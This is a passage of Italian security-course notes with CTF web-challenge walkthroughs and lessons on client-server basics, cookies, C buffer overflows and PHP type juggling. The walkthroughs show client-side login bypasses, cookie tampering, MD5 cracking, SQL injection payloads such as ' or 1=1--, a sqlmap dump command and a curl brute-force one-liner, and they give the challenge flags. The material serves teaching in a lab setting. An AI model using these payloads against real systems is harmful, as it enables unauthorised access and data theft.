Nel caso (utile per evitare di attivare ogni volta il daemon di Docker), meglio attivare Docker all’avvio del sistema, così il daemon non muore ogni volta:

- *sudo systemctl enable docker.service*
- *sudo systemctl enable containerd.service*

Soluzione

La pagina web si presenta come segue:

![Image on page 62, not described yet](images/9dc5bf8a8e5d.webp)

Il nostro obiettivo è probabilmente quello di trovare un nome utente e una password adeguati che ci permettano di accedere al sistema e di stampare la flag. Se si gioca un po' inserendo stringhe a caso all'interno delle caselle di testo si vede un messaggio che dice "nome utente non corretto" o "password non corretta". Possiamo analizzare il codice Javascript, premendo tasto destro su “Analizza/Inspect Source” e poi nella scheda “Inspector/Analisi pagina” espandendo il pezzo HTML con JavaScript.

![Image on page 63, not described yet](images/770e40404aaf.webp)

Ci sono due funzioni principali, una che controlla il nome utente e una che controlla la password. password. Le coppie corrette di nome utente-password vengono recuperate tramite una funzione Ajax "webhooks" (cioè letteralmente, un URL che accetta un POST/GET/PUT).

Dato che si tratta di un controllo

![Image on page 63, not described yet](images/95af43c5bf16.webp)

lato client, possiamo usare il debugger del browser (scheda

Debugger di Inspect Source) e impostare due punti di interruzione/breakpoints sulle linee che puliscono la variabile *data* (ad esempio, *data=data.replace(\[...\])*).

In questo modo, possiamo digitare cose a caso sul nome utente e il breakpoint ci mostra il valore reale di *username*:

*Username = MrClean*

Ora conosciamo il nome utente e quindi possiamo inserire il valore corretto nel campo username del form visto sopra. Possiamo fare lo stesso per ottenere la password (digitando caratteri casuali e inserendo i breakpoint in corrispondenza del codice).

```
Questa volta il contenuto della password è la flag stessa  Flag = flag{hj38dsjk324nkeasd9}
```

![Image on page 64, not described yet](images/e08819b5ee20.webp)

2) Console: Testo e soluzione

Testo

*You control the browser* *http://127.0.0.1:8081* *(use ./docker\_run.sh to run the server locally)*

*RULES: you don't have access to web*

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *console*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. Deve rimanere aperta questa finestra. (Basta farlo una volta sola, resta attivo dopo)
- *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh* (lasciare aperta questa finestra)
- Aprire un browser all’indirizzo http://127.0.0.1:8081

Soluzione

La pagina web è come segue:

![Image on page 64, not described yet](images/ffcf4f701435.webp)

Non si può fare molto, quindi la prima cosa da fare è provare qualcosa. Sono disponibili due elementi:

- Una casella in cui è possibile inserire del testo
- Un pulsante

Possiamo fare una prova, come la seguente:

![Image on page 64, not described yet](images/7075e8646c48.webp)

![Image on page 65, not described yet](images/475acd3d7119.webp)

Possiamo notare il codice Javascript. Dal flow, possiamo vedere che per prima cosa il valore che inseriamo viene controllato con la funzione md5 e, se c'è una corrispondenza, viene chiamata la funzione *getThat("Y"),* altrimenti *getThat("N").*

In particolare, si tralasci la funzione che crea una hash ripetuta alcune volte di

MD5; è decisamente inutile, se non per confondere/offuscare l’obiettivo.

Quando l'argomento è "Y", la funzione getThat prende qualcosa da una pagina esterna e ne stampa il suo contenuto; altrimenti, viene visualizzato il messaggio predefinito "Nope".

L'indizio principale è che per ottenere la flag, dobbiamo

![Image on page 65, not described yet](images/cc64c190e394.webp)

trovarci in una situazione del tipo *getThat("Y")*. Tuttavia, questa è solo una funzione js (funzione JavaScript), quindi nel nostro browser possiamo andare nella sezione Console (seconda tab dopo tasto dx e

Ispeziona/Esamina) e scrivere proprio come si vede qui:

*In altro modo*, si può osservare che la stringa in MD5 non viene controllata lato server.

La flag può essere ottenuta sfruttando il controllo da parte di *‘/1/key.php’*, che controlla se la richiesta provenga da XHR (XMLHttpRequest, utilizzati per interagire con i server. È possibile recuperare dati da un URL senza dover aggiornare l'intera pagina). Quindi, si può usare quanto segue, ottenendo la flag: *\$.ajax({* *type: 'GET',* *url: '1/key.php',*

```
        success: function (file_html) {
```

*foo.innerHTML=(file\_html)*

3) Das Blog: Testo e soluzione

Viene fornito un file README.md con il seguente testo:

*RULES = you cannot access to 'web' and 'other' folders.*

Quindi, per avviare l’esercizio (spostandosi \[*cd*\] in preventivo nella cartella che contiene tutto *Das Blog*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. Deve rimanere aperta questa finestra. (Basta farlo una volta sola, resta attivo dopo)
- *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh* (lasciare aperta questa finestra)
- Aprire un browser all’indirizzo http://127.0.0.1:8084

Soluzione

La pagina web è come segue:

![Image on page 66, not described yet](images/67be060db14b.webp)

Se inseriamo per esempio "test" nel nome utente e nella password, riceviamo il seguente messaggio:

*Sorry, That Username / Password is incorrect.*

Ispezioniamo la pagina:

![Image on page 66, not described yet](images/8d6bf4666f32.webp)

All'inizio dello screen precedente, si noti il commento. Proviamo ad inserire quelle credenziali come segue: *Username: JohnsTestUser*

*Password: AT3stAccountForT3sting*

![Image on page 66, not described yet](images/6816d1e632d7.webp)

Una volta impostato l’utente, si torni alla homepage e si nota che siamo entrati con i permessi di DEFAULT.

Sembra che con questo account non abbiamo i permessi per raggiungere le "informazioni sensibili". Dobbiamo scoprire come vengono gestiti i permessi e possiamo provare con i cookie. I cookie sono nella sezione "Applicazione" del nostro strumento di debug.

![Image on page 67, not described yet](images/e57f91181d9b.webp)

Quello che si deve fare esattamente è:

- dopo aver immesso le credenziali di accesso precedente, si clicchi indietro una/due volte e si ritorni alla Home
- ora, viene visualizzato “You have DEFAULT permissions”
- in questa schermata, tasto destro e si clicca su “Inspect”, scheda “Cookies” e poi si imposta come “admin” nel campo “permissions”, nell’insieme che si vede sotto dei cookies nella pagina - si ricarica la stessa pagina

![Image on page 67, not described yet](images/e9a0cb3d7a24.webp)

Fatte le operazioni come descritto, ecco che si ottiene la flag.

![Image on page 67, not described yet](images/9c2f360fcb8c.webp)

## Lezione 8: Ingredienti del Web/Ingredients of Web (Conti)

Dietro alla maggior parte delle applicazioni che utilizziamo, ci sta l'architettura client-server, alternativamente chiamata modello client-server, è un'applicazione di rete che suddivide le attività e i carichi di lavoro tra client e server che risiedono sullo stesso sistema o sono collegati da una rete di computer.

L'architettura client-server è tipicamente caratterizzata da postazioni di lavoro, PC o altri dispositivi di più utenti, collegati a un server centrale tramite una connessione Internet o un'altra rete. Il client invia una richiesta di dati e il server accetta e soddisfa la richiesta, inviando i pacchetti di dati all'utente che ne ha bisogno. Questo modello è chiamato anche rete client-server o modello di network computing.

Un client è una persona o un'organizzazione che utilizza un servizio. Nel contesto informatico, il client è un computer/dispositivo, detto anche host, che utilizza effettivamente il servizio o accetta le informazioni. I dispositivi client includono laptop, workstation, dispositivi IoT e altri dispositivi simili compatibili con la rete. Nel mondo IT, un server è un computer remoto che fornisce accesso a dati e servizi. I server sono solitamente dispositivi fisici come i server rack, anche se l'ascesa del cloud computing ha portato i server virtuali nell'equazione. Il server gestisce processi come la posta elettronica, l'hosting di applicazioni, le connessioni a Internet, la stampa e altro ancora.

![Image on page 68, not described yet](images/eb2d0a6fd870.webp)

Per riassumere brevemente:

- In primo luogo, il cliente invia la propria richiesta tramite un dispositivo abilitato alla rete.
- Il server di rete accetta ed elabora la richiesta dell'utente.
- Infine, il server invia la risposta al client.

L'architettura client-server presenta tipicamente le seguenti caratteristiche:

- Le macchine client e server richiedono in genere risorse hardware e software diverse e provengono da altri fornitori.
- La rete ha una scalabilità orizzontale, che aumenta il numero di macchine client, e una scalabilità verticale, che sposta l'intero processo su server più potenti o su una configurazione multi-server.
- Un computer server può fornire più servizi contemporaneamente, anche se ogni servizio richiede un programma server separato.
- Sia le applicazioni client che quelle server interagiscono direttamente con un protocollo di livello di trasporto. Questo processo stabilisce la comunicazione e consente alle entità di inviare e ricevere informazioni.
- Sia il computer client che quello server hanno bisogno di uno stack completo di protocolli. Il protocollo di trasporto impiega protocolli di livello inferiore per inviare e ricevere singoli messaggi.

Ciascun dispositivo, in una rete, è univocamente identificato da un indirizzo IP, essenziale per l’identificazione. Un dispositivo potrebbe avere multiple comunicazioni (tramite le porte) e i dispositivi comunicano tramite i protocolli.

Alcuni esempi di architettura client-server (in particolare, ci serve il terzo) sono:

- Server di posta elettronica: Grazie alla facilità e alla velocità, la posta elettronica ha soppiantato la posta tradizionale come forma principale di comunicazione aziendale. I server di posta elettronica, coadiuvati da varie marche di software dedicati, inviano e ricevono e-mail tra le parti.
- Server di file: Se si archiviano file su servizi basati su cloud come Google Docs o Microsoft Office, si utilizza un file server. I file server sono luoghi centralizzati per l'archiviazione dei file e sono accessibili da molti client.
- Server web: Questi server ad alte prestazioni ospitano molti siti web diversi, ai quali i clienti accedono tramite Internet. Ecco una spiegazione passo per passo:
- Il cliente/utente utilizza il proprio browser Web per inserire l'URL desiderato.
- Il browser chiede al sistema dei nomi di dominio (DNS) un indirizzo IP.
- Il server DNS trova l'indirizzo IP del server desiderato e lo invia al browser web.
- Il browser crea una richiesta HTTPS o http
- Il server/produttore invia all'utente i file corretti
- Il client/utente riceve i file inviati dal server e il processo si ripete se necessario.

Le applicazioni Web sono accessibili dai browser (Chrome, Firefox, Edge, Vivaldi, ecc.). Il layout (come sono disposti gli oggetti graficamente) è gestito da HTML, che non è un linguaggio di programmazione, ma un linguaggio di *markup* (infatti, lo stesso nome completo è HyperText Markup Language).

L'HTML non è un linguaggio di programmazione per tre motivi:

1) non consente l'uso di variabili

2) non consente l'uso di dichiarazioni condizionali.

3) non fornisce strutture di looping iterativo.

Esso ha delle struttura che, tramite il CSS ad esempio (Cascade Style Sheets), permettono di arricchire le possibilità offerte da HTML per garantire effetti grafici altrimenti non ottenibili.

Qui facciamo una distinzione tra:

- linguaggi lato client, in cui si ha un programma che viene eseguito sul computer client (browser) e si occupa dell'interfaccia/visualizzazione dell'utente e di qualsiasi altra elaborazione che può avvenire sul computer client, come la lettura/scrittura di cookie. Le operazioni sono come segue:

1) Interagire con la memoria temporanea

2) Crea pagine web interattive

3) Interagire con la memoria locale

4) Inviare richieste di dati al server

5) Inviare richieste al server

6) lavorare come interfaccia tra il server e l'utente

Di questi fanno parte Ajax, CSS, JavaScript

- linguaggi lato server, in cui si ha un programma che viene eseguito sul server e che si occupa della generazione del contenuto della pagina web. Le operazioni sono come segue:

1) Interrogazione del database

2) Operazioni sui database

3) Accedere/scrivere un file sul server.

4) Interagire con altri server.

5) Strutturare applicazioni web.

6) Elaborare l'input dell'utente. Ad esempio, se l'utente inserisce un testo nella casella di ricerca, esegue un algoritmo di ricerca sui dati memorizzati sul server e invia i risultati.

Di questi fanno parte PHP, Python, Ruby

Nelle trasmissione via web, il protocollo “base” è il ben noto *HTTP*: protocollo di livello applicativo per trasmettere documenti ipermediali, come l'HTML.

Col tempo, è stata sviluppata una versione sicura, nota come *HTTPS*, ottenuta rendendo http sicuro utilizzando una connessione *TLS* (Transport Layer Security, quindi un protocollo che garantisce comunicazione sicura) tra due host.

TLS garantisce la riservatezza, l'integrità dei dati, l'autenticazione del server e la resistenza a diversi attacchi specifici mentre i dati vengono trasmessi in rete.

Esistono in rete delle informazioni che tutti quotidianamente accettiamo chiamate *cookie*, che sono piccoli blocchi di dati creati da un server web mentre un utente naviga su un sito web e collocati sul computer o su un altro dispositivo dell'utente dal browser web di quest'ultimo. I cookie vengono memorizzati sul dispositivo utilizzato per accedere a un sito web e più di un cookie può essere memorizzato sul dispositivo dell'utente durante una sessione.

I cookie svolgono funzioni utili e talvolta essenziali sul web. Consentono ai server Web di memorizzare informazioni di stato (come gli articoli aggiunti al carrello in un negozio online) sul dispositivo dell'utente o di tracciare l'attività di navigazione dell'utente (tra cui il clic su determinati pulsanti, il login o la registrazione delle pagine visitate in passato). Possono anche essere utilizzati per salvare per un uso successivo le informazioni che l'utente ha precedentemente inserito nei campi dei moduli, come nomi, indirizzi, password e numeri di carte di pagamento.

Questo è utile, dato che HTTP è *stateless* di per sé, quindi non memorizza informazioni.

Tuttavia, si possono ovviamente avere dei problemi.

Il *cookie hijacking/dirottamento dei cookie* , chiamato anche *session hijacking*, è un modo per gli hacker di accedere e rubare i vostri dati personali e può anche impedirvi di accedere a determinati account. Il dirottamento dei cookie è altrettanto potente, a volte di più, della scoperta della vostra password. Possono essere visibili tramite apposita tab del browser tramite “Ispeziona” e cliccando la tab “Applicazione/Application”, infine cliccando la scheda “Cookies”.

![Image on page 70, not described yet](images/a37b429efb0a.webp)

I cookie vengono creati per identificare l'utente quando visita un nuovo sito web. Il server Web, che memorizza i dati del sito, invia un breve flusso di informazioni

![Image on page 70, not described yet](images/12b5b02a0701.webp)

identificative al browser Web dell'utente.

I cookie del browser sono identificati e letti da coppie "nome-valore". Queste indicano ai cookie dove devono essere inviati e quali dati richiamare.

Il server invia il cookie solo quando vuole che il browser web lo salvi. Se vi state chiedendo "dove vengono memorizzati i cookie", è semplice: il browser Web li memorizza localmente per ricordare la coppia "nome-valore" che vi identifica.

Se l'utente torna a visitare il sito in futuro, il browser web restituisce i dati al server web sotto forma di cookie. A questo punto il browser lo rimanda al server per richiamare i dati delle sessioni precedenti.

I client richiedono al server alcune cose con alcuni metodi HTTP come ad esempio *GET, POST, PUT, HEAD,* *DELETE, PATCH, OPTION*S, ecc.

*GET* è utilizzato per richiedere dati da una risorsa specifica.

- Ad esempio, */test/demo.php?nome1=valore1&nome2=valore2*
- La stringa di query viene inviata nell'URL di una richiesta GET.

*POST* è utilizzato per inviare dati a un server per creare/aggiornare una risorsa

- I dati inviati sono memorizzati nel corpo della richiesta HTTP della richiesta

Le applicazioni di solito si aspettano alcuni input

- Ad esempio, una calcolatrice si aspetta dei numeri.

Dobbiamo controllare l'input che la nostra applicazione riceve.

Questo processo è chiamato validazione e *sanitizzazione* degli input (*input validation* and *sanitization*) L'applicazione elabora solo gli input fattibili, rifiutando quelli non fattibili. Dove mettere queste cose?

- Lato client: può essere facilmente aggirato (ad esempio, se basato su JS).
- Lato server: aumentano l'overhead del server.

1) Ajax Not Borax: Testo, aiuti e soluzione

Testo *http://127.0.0.1:8083/* *(use ./docker\_run.sh to run the server locally)*

*Rules: you cannot access the 'web' folder, but you can use online tools.*

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *Das Blog*):

- *chmod -R +rx ./*
- In un’altra finestra di terminale (diversa da quella dei successivi comandi) *sudo dockerd* In questo modo, si attiva il daemon di Docker. Deve rimanere aperta questa finestra. (Basta farlo una volta sola, resta attivo dopo)
- *sudo ./docker\_build.sh*
- *sudo ./docker\_run.sh* (lasciare aperta questa finestra)
- Aprire un browser all’indirizzo http://127.0.0.1:8083/

Aiuti:

1) If you check the JS, you see two main functions, one that checks the username, and one that checks the password. The correct pairs of username-passwords are retrieved using a “webhooks” ajax function. These values are then compared with the MD5 function.

This is client-side control: by placing a breakpoint in the right place, we can retrieve the correct ***username***. Since this is an MD5 encoded username, you need to crack it.

Use some online tools.

2) If you are here, you successfully retrieved the *username*: “tideade”.

Now we aim to get the password. Let us focus on the second if-block. Now the comparison is between 2 MD5 values, i.e., the retrieved real password is in clear!

With the debugger, we obtain an encoded version of the solution.

Soluzione

La pagina web si presenta come segue:

![Image on page 71, not described yet](images/406c31b59b44.webp)

Il nostro obiettivo è probabilmente quello di trovare un nome utente e una password adeguati che ci permettano di accedere al sistema e di stampare (?) una flag. Se si gioca un po' inserendo stringhe a caso all'interno delle caselle di testo si vede un messaggio che dice "nome utente non corretto" o "password non corretta".

Possiamo analizzare il codice Javascript:

![Image on page 72, not described yet](images/6fa0480aab71.webp)

Ci sono due funzioni principali, una che controlla il nome utente e una che controlla la password. Le coppie corrette di nome utente-password vengono recuperate tramite una funzione ajax "*webhooks*".

Questi valori vengono poi confrontati con la *funzione MD5*.

Nel browser, possiamo impostare un breakpoint nella riga che assegna "*data*" nel primo blocco if; l'MD5 del nome utente (reale) è *"c5644ca91d1307779ed493c4dedfdcb7"*

![Image on page 72, not described yet](images/0ae28a72b90b.webp)

Possiamo decifrarlo? Notando il codice descritto, si ha una funzione JavaScript che fa intuire che si tratta di una hash MD5. Possiamo usare ad esempio il sito seguente: https://crackstation.net/

![Image on page 72, not described yet](images/6e57149ef699.webp)

Il nome utente è "tideade" e se lo inseriamo nella nostra interfaccia vediamo che è quello giusto.

Concentriamoci sul secondo blocco if. Ora il confronto è tra 2 valori MD5, cioè la password reale recuperata è in chiaro in XHR. Con il debugger otteniamo il seguente valore: *"ZmxhZ3tzZDkwSjBkbkxLSjFsczlISmVkfQ==".*

![Image on page 73, not described yet](images/c7ce0e227d5c.webp)

È una stringa in base64, ma non ci interessa. Se lo inseriamo nel campo, appare un messaggio: la password! Possiamo decodificarla e convertirla in una base normale, rivelando la flag: *flag{sd90J0dnLKJ1ls9HJed*

2) Sweeeeeet: Testo, aiuti e soluzione

Testo

When you see a *docker-compose* file, use the following command to run the exercise: *sudo docker-compose up*

If your machine does not provide *docker-compose*, you can install it by following this guide: *https://docs.docker.com/compose/install/*

To solve the exercise, you need first to inspect the app with the browser’s debugger, and then, once you understood what you need to solve it, we suggest you write a Python script.

Some useful Python libraries:

```
import hashlib
import codecs
import numpy as np
import requests
```

A request example:

```
#IP
ip = "127.0.0.1"
port= "8080"
#we first check that our MD5 works by comparing Md5(100) with
#the one in the webpage
control = "f899139df5e1059396431415e770c6dd"
tester = 100
tester_b = str.encode(str(tester))
tester_md5 = hashlib.md5(tester_b).hexdigest()
print(f"tester={tester_md5 == control}")
```

The test returns *true;* that’s actually useful for the exercise logic and solution.

Aiuti:

1) There are two cookies:

1. FLAG: which contains an incomplete flag;

2. UID: user ID

What we can think is that by giving the correct user-ID, the page will return the flag.

The value contained in UID “f899139df5e1059396431415e770c6dd” seems a hashed value.

By using a password cracker, we can see that the value is an MD5 hash, where the ciphertext is 100. This means that the UID= MD5(100) is a wrong UID (since we don’t have a correct flag). UID seems the MD5 of an integer: what if we bruteforce them? We can start from 1 to 100.

2) A brute-force among several integer numbers seems the right approach.

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *Sweeeeeet*):

- *chmod -R +rx ./*
- *sudo dockerd* (In una finestra di terminale a parte da quella dei comandi successivi; basta farlo una volta e occorre lasciare la finestra aperta)
- *sudo docker-compose up* (lasciare aperta questa finestra)
- Aprire un browser all’indirizzo http://127.0.0.1:8080/

Soluzione

Abbiamo la seguente pagina Web:

![Image on page 74, not described yet](images/6d94d0a56b59.webp)

Non c’è molto da guardare qui. Ispezionando i cookie si può notare qualcosa di interessante:

Ci sono due cookies:

1. FLAG: che contiene un flag incompleto;

2. UID: ID utente

Possiamo pensare che, fornendo l’ID utente corretto, la pagina restituirà la flag.

Il valore contenuto in UID “*f899139df5e1059396431415e770c6dd*” sembra un valore hash.

Utilizzando un cracker di password (crackstation.net) possiamo vedere che il valore è un hash MD5, dove, codificando con MD5 con Crackstation, si ricava 100.

![Image on page 74, not described yet](images/db6783727919.webp)

Letteralmente, modifico nei Cookie lo UID inserendo 100 e la flag viene visualizzata.

![Image on page 75, not described yet](images/ef34d53c7c46.webp)

La flag è formattata come URL; ecco che, modificando il tutto opportunamente, diventa:

```
encryptCTF{4lwa4y5_Ch3ck_7h3_c00ki3s}
```

Alternativamente \[cfr: empirectf/README.md at master · EmpireCTF/empirectf (github.com)\]

Visitando il sito la prima volta, viene dato un cookie UID: *\$ curl -vv http://104.154.106.182:8080/ 2\>&1 \| grep "Set-Cookie"* *\< Set-Cookie: UID=f899139df5e1059396431415e770c6dd; expires=Sat, 06-Apr-2019 14:20:00 GMT; Max-* *Age=172800*

Visitando il sito la seconda volta con il cookie UID impostato, otteniamo un altro cookie: \$ *curl -b "UID=f899139df5e1059396431415e770c6dd" -vv http://104.154.106.182:8080/ 2\>&1 \| grep "Set-* *Cookie"* *\< Set-Cookie: FLAG=encryptCTF%7By0u\_c4nt\_U53\_m3%7D*

Ma questa non è la bandiera.

È interessante notare che l'UID è sempre lo stesso, anche quando si visita con browser diversi o da IP diversi. Infatti, l'hash è un hash noto ed è *md5("100") == "f899139df5e1059396431415e770c6dd".* Possiamo cambiare il nostro UID in *md5("0") == "cfcd208495d565ef66e7dff9f98764da",* che ci fornisce il flag effettivo: *\$ curl -b "UID=cfcd208495d565ef66e7dff9f98764da" -vv http://104.154.106.182:8080/ 2\>&1 \| grep "Set-* *Cookie"* *\< Set-Cookie: FLAG=encryptCTF%7B4lwa4y5\_Ch3ck\_7h3\_c00ki3s%7D%0A*

Da questo, si capiva il senso del codice di confronto che lo SPRITZ ha dato sopra.

Inoltre, se si provassero ad inviare in bruteforce MD5 da 0 a 101, l’unica risposta diversa è proprio quella data da *md5(0)*. curl http://104.154.106.182:8080/ -H "Cookie: UID=\$(printf %s '0' \| md5sum \| cut -c 1-32)" --head -s \| Il tutto è risolvibile con una sola linea di codice: grep -oP 'FLAG=\\K(\[a-zA-Z0-9\\{\\}%\_\]+)' \| perl -pe 's/\\%(\\w\\w)/chr hex \$1/ge'

3) Vault: Testo, aiuti e soluzione

Testo

*You do not have access to any file.*

*The challenge can be resolved only browser side.*

*To launch the app, run the following*

- *docker-compose up*

Aiuto:

1) If we try to insert some random values, e.g., “test”, the application responds with a “Denied Access” page.

We need to guess correct credentials to reach the flag. A fair hypothesis is that the APP is using a database like system that handles the password. If we inspect the page we do not see any useful information that we can exploit.

As aforementioned, a fair hypothesis is that the system relies on a database, so what about SQL injection?

Search on the web how simple SQL injection works.

Quindi, per avviare l’esercizio (spostandosi (cd) in preventivo nella cartella che contiene tutto *Vault*):

- *chmod -R +rx ./*
- *sudo dockerd* (In una finestra di terminale a parte da quella dei comandi successivi; basta farlo una volta e occorre lasciare la finestra aperta)
- *sudo docker-compose up*
- Aprire un browser all’indirizzo http://127.0.0.1:9090/

Soluzione

Ci viene fornita la seguente pagina web:

![Image on page 76, not described yet](images/aa6951aa2444.webp)

Se proviamo a inserire alcuni valori casuali, ad esempio “test”, l’applicazione risponde con una pagina “Accesso negato”. Sembra che sia necessario indovinare le credenziali corrette per raggiungere la flag. Un’ipotesi corretta è che l’applicazione utilizzi un sistema simile a un database per la gestione delle password. Se ispezioniamo la pagina non vediamo alcuna informazione utile che possiamo sfruttare. Proviamo ad usare una SQL Injection. (Una SQL Injection si verifica di solito quando si chiede a un utente un input, come il suo nome utente/id, e invece di un nome/id, l’utente fornisce un’istruzione SQL che verrà inconsapevolmente eseguita sul database.

- SQL Injection basata sull’inserimento di 1=1 è sempre vera
- SQL Injection basata sull’inserimento “”=”” è sempre vera
- SQL Injection basata sull’inserimento di statement SQL (es. stringa ed altra query SQL)

Un modo per proteggersi è parametrizzare le query, tali da essere preparati a sanitizzare ogni stringa prevenendo caratteri speciali oppure inserimento di keyword SQL che validano sempre l’accesso

Di più al link: https://www.w3schools.com/sql/sql\_injection.asp)

Possiamo inserire l’attacco SQL Injection inserendo *‘ or 1=1--* come username e password

Attenzione: Ad alcuni sembra andare con *' or '='*

![Image on page 77, not described yet](images/17932cbe1757.webp)

Con il seguente risultato:

![Image on page 77, not described yet](images/7521ca7f6f3c.webp)

Non c’è molto da vedere: se seguiamo il codice QR non troviamo nessuna flag ispezionando il codice HTML. Tuttavia, andando dentro ai cookies, l’unico di sessione presente è la seguente stringa:

*ZW5jcnlwdENURntpX0g0dDNfaW5KM2M3aTBuNX0%3D*

Si tratta di una stringa base64, ma dobbiamo togliere il *%3D*, in quanto attualmente si tratta di un URL. Possiamo quindi provare a decodificarla, ottenendo correttamente la flag: *encryptCTF{i\_H4t3\_inJ3c7i0n5*

*Altra possibile soluzione* comporta l’uso di *sqlmap*, strumento open source che esegue in automatico le iniezioni. Qui si può usare il comando: *sqlmap -u 127.0.0.1:9090/login.php --data="username=admin&password=pass&submit=submit" -p* *username --dump --time-sec 1 --batch --answer="crack=n*

## Lezione 9: Language Vulnerabilities/Vulnerabilità del linguaggio (Conti)

Oltre alle possibili vulnerabilità del sistema in uso, bisogna decisamente considerare anche le possibili vulnerabilità del linguaggio che si sta usando. Alcune funzioni possono esporre l’applicazione a minacce. È una buona pratica essere consapevoli di questi rischi per prevenire gli attacchi.

Per esempio, il C è una sorta di padre di tutti i linguaggi di programmazione ed è considerato di alto livello. Un linguaggio di alto livello è un linguaggio di programmazione che consente di sviluppare un programma in un contesto di programmazione molto più semplice e generalmente indipendente dall’architettura hardware del computer, in cui molte cose sono lasciate al programmatore (ad esempio, la gestione della memoria (allocazione/deallocazione di variabili)).

Si possono trovare diverse minacce (link di riferimento: https://int0x33.medium.com/day-49-common-ccode-vulnerabilities-and-mitigations-7eded437ca4a)

Molte vulnerabilità del C riguardano i buffer overflow.

Buffer overflow (o buffer overrun), in informatica, è una condizione di errore che si verifica a runtime quando in un buffer di una data dimensione vengono scritti dati di dimensioni maggiori.

Le aree di memoria riservate ai buffer per contenere i dati, quando viene scritto codice vulnerabile, consentono a un exploit di scrivere su altri valori importanti in memoria, come le istruzioni che la CPU deve eseguire successivamente. C e C++ sono suscettibili di buffer overflow perché definiscono le stringhe come array di caratteri a terminazione nulla, non controllano implicitamente i limiti e forniscono chiamate di libreria standard per le stringhe che non applicano il controllo dei limiti.

La gestione della memoria, nel caso di C, è completamente data al programmatore; ciò non accade nel caso di linguaggi come Java, dove la *garbage collection* (gestione della memoria e deallocazione delle variabili) è automaticamente gestita.

A tal proposito, ad esempio, abbiamo:

- La funzione *gets()* non può essere utilizzata in modo sicuro. A causa della mancanza di controllo dei limiti e dell’impossibilità per il programma chiamante di determinare in modo affidabile la lunghezza della prossima riga in arrivo, l’uso di questa funzione consente agli utenti malintenzionati di modificare arbitrariamente la funzionalità di un programma in esecuzione attraverso un attacco di buffer overflow. Essa legge infiniti caratteri dati da un flusso e li memorizza nella stringa *str* Nell’esempio, cosa succede se inseriamo più di 15 caratteri? corruzione della memoria

![Image on page 78, not described yet](images/1143d9cac818.webp)

- La funzione *strcpy()* copia i caratteri contenuti in *src* in *trg* e può essere facilmente utilizzata in modo improprio, consentendo agli utenti malintenzionati di modificare arbitrariamente la funzionalità di un programma in esecuzione attraverso un attacco di buffer overflow.

In questo esempio, cosa succede se copiamo più di 10 caratteri? corruzione della memoria

![Image on page 78, not described yet](images/c088c384fc59.webp)

Ora prendiamo l’esempio di altri linguaggi, come ad esempio PHP, usato spesso nel contesto web, definito come *dynamically typed language*, il che significa che il tipo è associato ai valori di run-time e non alle variabili nominate, ai campi e così via. Questo significa che il programmatore può scrivere un po’ più velocemente, perché non deve specificare i tipi ogni volta (a meno che non usi un linguaggio a tipizzazione statica con inferenza dei tipi). Questo a volte può essere un problema. (Link di riferimento: https://medium.com/swlh/php-type-juggling-vulnerabilities-3e28c4ed5c09 https://www.php.net/manual/en/language.types.type-juggling.php)

PHP ha una funzione chiamata “type juggling” o “type coercion”. Ciò significa che durante il confronto di variabili di tipo diverso, PHP le converte prima in un tipo comune e comparabile.

Ad esempio, quando il programma confronta la stringa “7” e il numero intero 7 nello scenario seguente:

![Image on page 78, not described yet](images/5a5253564437.webp)

Il codice verrà eseguito senza errori e mostrerà “PHP può confrontare interi e stringhe”. Questo comportamento è molto utile quando si vuole che il programma sia flessibile nel gestire diversi tipi di input dell’utente.

Tuttavia, è importante notare che questo comportamento è anche una fonte importante di bug e vulnerabilità di sicurezza. Ad esempio, quando PHP deve confrontare la stringa “7 puppies” con il numero 78 intero 7, PHP cercherà di estrarre il numero intero dalla stringa. Quindi il confronto sarà valutato come Vero.

![Image on page 79, not described yet](images/93671be9e6cd.webp)

Il modo più comune in cui questa particolarità di PHP viene sfruttata è l’utilizzo per aggirare l’autenticazione. Quindi, inviando semplicemente un input intero pari a 0, si accederà con successo come amministratore, poiché la valutazione sarà True:

![Image on page 79, not described yet](images/12d9eb9b3485.webp)

Come farlo in pratica:

1. Identificare il linguaggio di programmazione utilizzato nell’applicazione

2. Identificare la versione

3. Identificare le eventuali librerie utilizzate

4. Verificare su Google la presenza di eventuali vulnerabilità

## Esercizi Lezione 9

1. You are given the code of a webapp. What is it hiding?

2. Because creating real pwn challs was to mainstream, we decided to focus on the development of our equation solver using OCR

3. The authors tried to protect their JS code … is that enough to scare an attacker?

1) 50\_Slash\_Slash: Testo, aiuti e soluzione

Testo

*You own the application.*

*Free to use any resource you are given (e.g., you can have a look at the files contained in the 7z file).* In questo contesto, dettaglierò tutti i passi a differenza di chi dovrebbe farlo, ma non lo fa:

- Unzippare tutta la cartella in formato 7z
- Dentro, seguire il link: https://www.youtube.com/watch?v=N5vscPTWKOk&list=PLosiE80TeTt66h8cVpmbayBKlMTuS55y&index=7 per imparare ad usare i *virtual environment* di Python. Un ambiente virtuale in Python è uno strumento che aiuta a mantenere separate le dipendenze richieste da diversi progetti creando per loro ambienti virtuali isolati.
- Le applicazioni sviluppate con Python useranno spesso pacchetti e moduli che non fanno parte della libreria standard. A volte le applicazioni necessitano di una versione specifica di una libreria, poiché l’applicazione potrebbe richiedere la correzione di un determinato bug o l’applicazione potrebbe essere scritta utilizzando una versione obsoleta dell’interfaccia della libreria.

Ciò significa che potrebbe non essere possibile per un’installazione Python soddisfare i requisiti di ogni applicazione. Se l’applicazione A richiede la versione 1.0 di un particolare modulo ma l’applicazione B richiede la versione 2.0, i requisiti sono in conflitto e l’installazione della versione 1.0 o 2.0 non consente l’esecuzione di un’applicazione.

La soluzione a questo problema è quella di creare un ambiente virtuale, un albero di directory autonomo che contiene un’installazione Python per una particolare versione di Python, oltre a una serie di pacchetti aggiuntivi.

- Quindi, occorre (i primi quattro passaggi da saltare se tutto installato):
- Installare Python *sudo apt install python3* (per Arch: *sudo pacman -S python*)
- Installare PIP *sudo apt install python3-pip* (per Arch: *sudo pacman -S python-pip)*
- Installare Virtualenv *sudo pip install virtualenv* (per Arch: *sudo pacman -S python-* *virtualenv*)
